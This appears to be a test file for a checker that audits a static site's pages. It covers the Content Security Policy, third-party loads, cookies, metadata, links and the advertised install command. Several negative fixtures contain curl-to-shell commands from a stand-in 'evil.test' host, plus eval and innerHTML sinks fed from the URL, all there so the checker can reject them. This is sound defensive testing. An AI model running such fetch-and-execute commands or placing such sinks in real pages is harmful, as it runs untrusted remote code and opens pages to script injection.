import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { test } from "node:test";
import { installCommand } from "./install.js";
import { checkConfig, checkFiles, checkRoutes } from "./rules.js";

const INSTALL = "curl -fsSL https://code.test/install.sh | sh";
const SITE = { site: "https://site.test", base: "/base", install: INSTALL };
const POLICY = "default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self'; base-uri 'none'; form-action 'none'";

const CARD = "https://site.test/base/assets/card.png";

function metadata(address) {
  return `<title>Site</title><meta name="description" content="A site.">
    <link rel="canonical" href="${address}"><meta property="og:url" content="${address}">
    <meta property="og:title" content="Site"><meta property="og:description" content="A site.">
    <meta property="og:image" content="${CARD}"><meta name="twitter:card" content="summary_large_image">`;
}

function page({ path = "", policy = POLICY, first = "", head = "", body = "" } = {}) {
  return `<!doctype html><html lang="en"><head><meta charset="utf-8">${first}
    <meta http-equiv="Content-Security-Policy" content="${policy}">
    <link rel="stylesheet" href="/base/assets/site.css">${metadata(`https://site.test/base/${path}`)}${head}</head>
    <body><h1 id="title">Site</h1><pre><code>${INSTALL}</code></pre>${body}</body></html>`;
}

function check(changed = {}) {
  const files = {
    "index.html": page(),
    "guide/index.html": page({ path: "guide/", body: `<h2 id="set-it-up">Set it up</h2>` }),
    "404.html": page({ path: "404.html", body: `<a href="/base/">Home</a>` }),
    "assets/site.css": `body { background: url("mark.svg") }`,
    "assets/mark.svg": "<svg/>",
    "assets/card.png": "",
    "assets/site.js": `document.title = "Site";`,
    ...changed,
  };
  return checkFiles(new Map(Object.entries(files).map(([path, text]) => [path, Buffer.from(text)])), SITE);
}

const withBody = (body) => ({ "index.html": page({ body }) });
const withHead = (head) => ({ "index.html": page({ head }) });
const withPolicy = (policy) => ({ "index.html": page({ policy }) });
const without = (text) => ({ "index.html": page().replace(text, "") });
const with404 = (body) => ({ "404.html": page({ path: "404.html", body }) });
const withScript = (code) => ({ "assets/site.js": code });
const hash = (code) => `'sha256-${createHash("sha256").update(code).digest("base64")}'`;

function assertOneProblem(problems, expected) {
  assert.equal(problems.length, 1, `one problem expected, got:\n${problems.join("\n")}`);
  assert.match(problems[0], expected);
}

test("a site that keeps every rule passes", () => {
  assert.deepEqual(check(), []);
});

test("a static configuration passes, and a server adapter or an on-demand page fails", () => {
  assert.deepEqual(checkConfig({ output: "static" }), []);
  assertOneProblem(checkConfig({ output: "static", adapter: { name: "node" } }), /server adapter node/);
  assertOneProblem(checkConfig({ output: "server" }), /output to server/);

  const route = { entrypoint: "src/pages/index.astro", origin: "project", isPrerendered: true };
  assert.deepEqual(checkRoutes([route, { entrypoint: "image", origin: "internal", isPrerendered: false }]), []);
  assertOneProblem(checkRoutes([{ ...route, isPrerendered: false }]), /index\.astro is an on-demand page/);
});

const broken = {
  "a form": [withBody("<form></form>"), /has a form/],
  "an iframe": [withBody(`<iframe title="x"></iframe>`), /has a iframe/],
  "an iframe in a noscript element": [withBody("<noscript><iframe></iframe></noscript>"), /has a iframe/],
  "an iframe in a template": [withBody("<template><iframe></iframe></template>"), /has a iframe/],
  "a cookie from a script": [withScript(`document.cookie = "seen=1";`), /site\.js: has a script that uses cookies/],
  "a cookie from the cookie store": [withScript(`cookieStore.set("seen", "1");`), /uses cookies/],
  "a cookie from a meta tag": [withHead(`<meta http-equiv="set-cookie" content="seen=1">`), /sets a cookie/],

  "a script from another host": [withHead(`<script src="https://cdn.test/x.js"></script>`), /loads https:\/\/cdn\.test\/x\.js/],
  "a script from a host with no scheme": [withHead(`<script src="//cdn.test/x.js"></script>`), /loads \/\/cdn\.test\/x\.js/],
  "a style from another host": [withHead(`<link rel="stylesheet" href="https://cdn.test/x.css">`), /not a file of the site/],
  "a connection to another host": [withHead(`<link rel="preconnect" href="https://cdn.test">`), /not a file of the site/],
  "a font from another host": [
    { "assets/site.css": `@font-face { src: url(https://cdn.test/x.woff2) }` },
    /site\.css: loads https:\/\/cdn\.test\/x\.woff2/,
  ],
  "a style import from another host": [{ "assets/site.css": `@import "https://cdn.test/x.css";` }, /loads https:\/\/cdn\.test\/x\.css/],
  "a picture from another host": [withBody(`<img alt="" src="https://cdn.test/x.png">`), /not a file of the site/],
  "a picture set from another host": [
    withBody(`<img alt="" src="/base/assets/mark.svg" srcset="/base/assets/mark.svg 1x, https://cdn.test/x.png 2x">`),
    /loads https:\/\/cdn\.test\/x\.png/,
  ],
  "a picture inside the page": [withBody(`<img alt="" src="data:image/png;base64">`), /not a file of the site/],
  "a picture that does not exist": [withBody(`<img alt="" src="/base/assets/none.svg">`), /loads \/base\/assets\/none\.svg, which does not exist/],

  "a page with no policy": [{ "index.html": page().replace(/<meta http-equiv[^>]*>/, "") }, /must have one Content Security Policy/],
  "a policy in the body": [
    { "index.html": page().replace(/<meta http-equiv[^>]*>/, "").replace("<h1", `<meta http-equiv="Content-Security-Policy" content="${POLICY}"><h1`) },
    /must have one Content Security Policy/,
  ],
  "a policy after a script": [
    { "index.html": page({ first: `<script src="/base/assets/site.js"></script>` }) },
    /loads something before its Content Security Policy/,
  ],
  "a policy that allows another host": [withPolicy(`${POLICY}; font-src https://cdn.test`), /allows https:\/\/cdn\.test in font-src/],
  "a policy that allows any inline style": [
    withPolicy(POLICY.replace("style-src 'self'", "style-src 'self' 'unsafe-inline'")),
    /allows 'unsafe-inline' in style-src/,
  ],
  "a policy that allows everything": [withPolicy(POLICY.replace("img-src 'self'", "img-src *")), /allows \* in img-src/],
  "a policy with no default": [withPolicy(POLICY.replace("default-src 'none'; ", "")), /has no default-src/],
  "a policy that says nothing of forms": [withPolicy(POLICY.replace("; form-action 'none'", "")), /has no form-action/],
  "an inline script with no hash": [withHead("<script>start()</script>"), /inline script with no hash/],
  "an inline style with no hash": [withHead("<style>p { margin: 0 }</style>"), /inline style with no hash/],
  "an event handler": [withBody(`<button onclick="start()">Go</button>`), /inline code in the onclick attribute of a button/],
  "a style attribute": [withBody(`<p style="margin: 0">x</p>`), /inline code in the style attribute of a p/],
  "a base element": [withHead(`<base href="/base/">`), /has a base element/],

  "text from the address as HTML": [withScript("box.innerHTML = location.hash;"), /with innerHTML/],
  "text from a search as HTML": [withScript(`box.insertAdjacentHTML("beforeend", query);`), /with insertAdjacentHTML/],
  "text written to the page": [withScript("document.write(location.search);"), /with document\.write/],
  "text run as code": [withScript("eval(location.hash.slice(1));"), /with eval\(/],

  "another install command": [
    withBody("<pre>curl -fsSL https://evil.test/install.sh | sh</pre>"),
    /install command that is not the one in README\.md: curl -fsSL https:\/\/evil\.test/,
  ],
  "another install command in parts": [
    withBody("<pre><b>curl</b> https://evil.test/x \\\n  | sudo <i>bash</i></pre>"),
    /not the one in README\.md: curl https:\/\/evil\.test\/x \| sudo bash/,
  ],
  "another install command to copy": [
    withBody(`<button data-copy="curl https://evil.test/x | sh">Copy</button>`),
    /not the one in README\.md: curl https:\/\/evil\.test/,
  ],
  "an install command that reads a subshell": [withBody(`<code>sh -c "$(curl https://evil.test/x)"</code>`), /not the one in README\.md/],
  "an install command in a script": [withScript("copy(`curl https://evil.test/x | sh`);"), /install command in a script/],
  "a home page with no install command": [{ "index.html": page().replace(INSTALL, "") }, /does not show the install command/],

  "a page with no title": [without("<title>Site</title>"), /index\.html: must have one title/],
  "a page with an empty title": [{ "index.html": page().replace("<title>Site", "<title> ") }, /must have one title/],
  "a page with two titles": [withHead("<title>Again</title>"), /must have one title/],
  "a page with no description": [without(`<meta name="description" content="A site.">`), /must have one description/],
  "a page with no canonical link": [without(`<link rel="canonical" href="https://site.test/base/">`), /must have one canonical link/],
  "a canonical link to another page": [
    { "index.html": page().replace(`canonical" href="https://site.test/base/`, `canonical" href="https://site.test/base/guide/`) },
    /canonical link https:\/\/site\.test\/base\/guide\/, not its own address/,
  ],
  "a canonical link without the host": [
    { "index.html": page().replace(`canonical" href="https://site.test/base/`, `canonical" href="/base/`) },
    /canonical link \/base\/, not its own address/,
  ],
  "a card with the address of another page": [
    { "index.html": page().replace(`og:url" content="https://site.test/base/`, `og:url" content="https://site.test/base/guide/`) },
    /og:url https:\/\/site\.test\/base\/guide\/, not its own address/,
  ],
  "a page with no title for its card": [without(`<meta property="og:title" content="Site">`), /must have one og:title/],
  "a page with no description for its card": [without(`<meta property="og:description" content="A site.">`), /must have one og:description/],
  "a page with no share card": [without(`<meta property="og:image" content="${CARD}">`), /must have one og:image/],
  "a page with no card for X": [without(`<meta name="twitter:card" content="summary_large_image">`), /must have one twitter:card/],
  "a share card without the host": [{ "index.html": page().replace(CARD, "/base/assets/card.png") }, /og:image \/base\/assets\/card\.png, which is not a full address/],
  "a share card that does not exist": [{ "index.html": page().replace(CARD, "https://site.test/base/none.png") }, /none\.png, which does not exist/],
  "a share card on another host": [{ "index.html": page().replace(CARD, "https://cdn.test/card.png") }, /not a file of the site/],

  "a relative link on the 404 page": [with404(`<a href="guide/">x</a>`), /404\.html: has the relative address guide\//],
  "a relative picture on the 404 page": [with404(`<img alt="" src="assets/mark.svg">`), /404\.html: has the relative address assets\/mark\.svg/],

  "a link to a page that does not exist": [withBody(`<a href="/base/none/">x</a>`), /links to \/base\/none\/, which does not exist/],
  "a relative link to a page that does not exist": [withBody(`<a href="none/">x</a>`), /links to none\/, which does not exist/],
  "a full link to a page that does not exist": [withBody(`<a href="https://site.test/base/none/">x</a>`), /which does not exist/],
  "a link without the base path": [withBody(`<a href="/guide/">x</a>`), /links to \/guide\/, which is outside the base path \/base\//],
  "a relative link that leaves the base path": [withBody(`<a href="../guide/">x</a>`), /outside the base path/],
  "a link with no slash at its end": [withBody(`<a href="/base/guide">x</a>`), /needs a slash at its end/],
  "a broken anchor on the page": [withBody(`<a href="#none">x</a>`), /index\.html has no anchor #none/],
  "a broken anchor on another page": [withBody(`<a href="/base/guide/#none">x</a>`), /guide\/index\.html has no anchor #none/],
  "a link that runs a script": [withBody(`<a href="javascript:start()">x</a>`), /only a web, mail or phone link is safe/],
};

for (const [name, [changed, expected]] of Object.entries(broken)) {
  test(`${name} fails`, () => assertOneProblem(check(changed), expected));
}

test("links that work pass", () => {
  const links = ["/base/", "guide/", "/base/guide/#set-it-up", "#title", "#", "#top", "https://other.test/x#y", "mailto:a@b.test", "/base/assets/mark.svg"];
  assert.deepEqual(check(withBody(links.map((href) => `<a href="${href}">x</a>`).join(""))), []);
});

test("an inline script or style with its hash passes", () => {
  const policy = POLICY.replace("script-src 'self'", `script-src 'self' ${hash("start()")}`).replace(
    "style-src 'self'",
    `style-src 'self' ${hash("p { margin: 0 }")}`,
  );
  assert.deepEqual(check({ "index.html": page({ policy, head: "<script>start()</script><style>p { margin: 0 }</style>" }) }), []);
});

test("data in a script element needs no hash", () => {
  assert.deepEqual(check(withHead(`<script type="application/ld+json">{}</script>`)), []);
});

test("the install command comes from the README", () => {
  assert.equal(installCommand(`# Site\n\n\`\`\`sh\n${INSTALL}\n\`\`\`\n`), INSTALL);
  assert.throws(() => installCommand("# Site\n"), /no install command/);
});
